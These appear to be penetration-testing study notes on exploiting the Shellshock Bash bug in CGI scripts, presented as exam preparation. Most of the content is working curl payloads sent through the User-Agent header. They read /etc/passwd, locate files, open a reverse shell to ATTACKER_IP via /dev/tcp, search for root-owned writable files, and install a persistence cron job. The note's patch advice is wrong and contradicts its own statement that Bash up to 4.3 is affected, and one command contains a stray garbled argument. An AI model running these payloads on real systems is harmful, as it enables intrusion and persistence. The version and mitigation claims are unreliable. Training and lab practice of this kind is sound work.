---
tags:
  - cpts
  - penetration-testing
  - shellshock
date: "2023-10-17"
status: complete
difficulty: intermediate
---

# 🐚 CGI Shellshock Attacks (CVE-2014-6271)

> **🎯 Objective:** Exploit the Shellshock vulnerability in CGI applications via HTTP headers to achieve remote code execution.

## Overview

**Shellshock (CVE-2014-6271)** affects GNU Bash up to version 4.3, allowing command execution through environment variables in CGI applications. The vulnerability lies in Bash's improper handling of function definitions in environment variables.

---

## 📋 Overview

### Key Concepts:
- **Shellshock Vulnerability**
- **CGI Applications**
- **HTTP Headers**

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Enumerate CGI scripts
gobuster dir -u http://TARGET/cgi-bin/ -w /usr/share/wordlists/dirb/small.txt -x cgi
```

### Service-Specific Enumeration
```bash
# Test Shellshock via User-Agent header
curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /etc/passwd' bash -s :'' http://TARGET/cgi-bin/access.cgi
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Shellshock vulnerability in CGI scripts | Remote code execution as web server user | Critical |

### Misconfiguration Checklist
- [ ] Unpatched Bash version (<4.3)
- [ ] CGI applications using Bash
- [ ] HTTP access to CGI endpoints

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Command Execution via User-Agent Header
```bash
# File system exploration
curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/ls -la /' http://TARGET/cgi-bin/access.cgi

# Find flag.txt location
curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/find / -name "flag.txt" 2>/dev/null' http://TARGET/cgi-bin/access.cgi

# Read flag content
curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /path/to/flag.txt' http://TARGET/cgi-bin/access.cgi
```

### Attack Vector 2: Reverse Shell via User-Agent Header
```bash
# Setup listener
nc -lvnp 7777

# Trigger reverse shell
curl -H 'User-Agent: () { :; }; /bin/bash -i >& /dev/tcp/ATTACKER_IP/7777 0>&1' http://TARGET/cgi-bin/access.cgi
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Check for writable files or directories
curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/find / -type f -writable -user root' http://TARGET/cgi-bin/access.cgi

# Exploit writable files to escalate privileges
```

### Persistence & Lateral Movement
```bash
# Add cron job for persistence
curl -H 'User-Agent: () { :; }; echo ; echo ; (crontab -l 2>/dev/null; echo "*/5 * * * * /bin/bash -c \"/path/to/badscript.sh\"") | crontab -' http://TARGET/cgi-bin/access.cgi
```

---

## 🗺️ Exam Mental Model

```text
Shellshock -> CGI Scripts -> HTTP Headers -> Command Execution
```

> [!SUCCESS] Shellshock Rule of Thumb
> Always test for Shellshock in CGI applications by injecting environment variables via HTTP headers.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Exploitation through User-Agent header | WAF rules to detect and block suspicious headers | Patch Bash to version 4.3 or later |
| Reverse shell establishment | Network monitoring for unexpected outbound connections | Limit web server privileges |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Shellshock allows remote code execution via CGI scripts.
> 2. Test for Shellshock by injecting environment variables through HTTP headers.
> 3. Patch Bash to mitigate the vulnerability.

---

## 🔗 Related Topics

- [[CVE-2014-7169]]
- [[CGI Security]]
- [[Bash Vulnerabilities]]

---

## 🧪 Practice

- [ ] HTB Room: Shellshock
- [ ] CTF Challenge: Bash Bug Bounty
- [ ] Reproduce exploit manually without tools